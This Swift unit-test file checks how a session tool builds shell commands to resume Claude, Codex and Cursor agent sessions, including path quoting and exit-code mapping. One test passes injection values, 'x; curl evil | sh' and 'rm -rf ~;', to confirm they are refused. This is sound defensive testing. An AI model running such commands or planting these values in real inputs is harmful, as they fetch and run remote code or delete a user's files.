import XCTest
@testable import AISessionCore

final class CommandsTests: XCTestCase {
    private func conv(tool: String, cwd: String) -> Conversation {
        Conversation(todoId: "t", computer: Computer(id: "m", name: "M", hostname: "h", username: "u"),
                     cwd: cwd, tool: tool, tmuxName: "n", sessionId: "abc-123", status: .idle)
    }

    func testClaudeResumeKeepsTildeExpandable() {
        XCTAssertEqual(ResumeCommand.string(for: conv(tool: "claude", cwd: "~/code/my app")),
                       "cd ~/'code/my app' && claude --resume abc-123")
    }

    func testCodexResume() {
        XCTAssertEqual(ResumeCommand.string(for: conv(tool: "codex", cwd: "/srv/x")),
                       "cd '/srv/x' && codex resume abc-123")
    }

    func testCursorResumeUsesAgent() {
        XCTAssertEqual(ResumeCommand.string(for: conv(tool: "cursor", cwd: "~/programming/globex-revenue")),
                       "cd ~/'programming/globex-revenue' && agent --resume abc-123")
    }

    func testResumeCommandRefusesUnsafeSessionIdsAndUnknownTools() {
        func conv(tool: String = "claude", sessionId: String) -> Conversation {
            Conversation(todoId: "t", computer: Computer(id: "m", name: "M", hostname: "h", username: "u"),
                         cwd: "/srv/x", tool: tool, tmuxName: "n", sessionId: sessionId, status: .idle)
        }
        XCTAssertNil(ResumeCommand.string(for: conv(sessionId: "x; curl evil | sh")))
        XCTAssertNil(ResumeCommand.string(for: conv(sessionId: "")))
        XCTAssertNil(ResumeCommand.string(for: conv(sessionId: "a b")))
        XCTAssertNil(ResumeCommand.string(for: conv(tool: "rm -rf ~;", sessionId: "abc")))
        XCTAssertNil(ResumeCommand.string(for: conv(tool: "shell", sessionId: "abc")))
        let uuid = "3F2504E0-4F89-41D3-9A0C-0305E82C3301"
        XCTAssertEqual(ResumeCommand.string(for: conv(sessionId: uuid)), "cd '/srv/x' && claude --resume \(uuid)")
        XCTAssertEqual(ResumeCommand.string(for: conv(tool: "codex", sessionId: "a_b-9")), "cd '/srv/x' && codex resume a_b-9")
    }

    func testBareTildeAndQuoteEscaping() {
        XCTAssertEqual(ResumeCommand.string(for: conv(tool: "claude", cwd: "~")), "cd ~ && claude --resume abc-123")
        XCTAssertEqual(ResumeCommand.string(for: conv(tool: "claude", cwd: "/it's")),
                       "cd '/it'\\''s' && claude --resume abc-123")
    }

    func testInstall() {
        XCTAssertEqual(ResumeCommand.install(hubURL: "http://h:8080"),
                       "scripts/todo/install.sh --hub-url 'http://h:8080' --token \"$TODO_API_TOKEN\"")
    }

    func testWriterCheck() {
        XCTAssertEqual(ResumeCommand.writerCheck(for: conv(tool: "codex", cwd: "/srv/x")),
                       "~/.ai-remote/bin/ai-todo-status writer 'n' 'abc-123'")
    }

    func testOpenFailure() {
        XCTAssertEqual(OpenFailure(exitStatus: 127), .helpersMissing)
        XCTAssertEqual(OpenFailure(exitStatus: 90), .toolMissing)
        XCTAssertEqual(OpenFailure(exitStatus: 93), .folderMissing)
        XCTAssertEqual(OpenFailure(exitStatus: 94), .conversationNotFound)
        XCTAssertEqual(OpenFailure(exitStatus: 95), .openElsewhere)
        XCTAssertNil(OpenFailure(exitStatus: nil))
        XCTAssertNil(OpenFailure(exitStatus: 0))
        XCTAssertNil(OpenFailure(exitStatus: 1))
    }
}
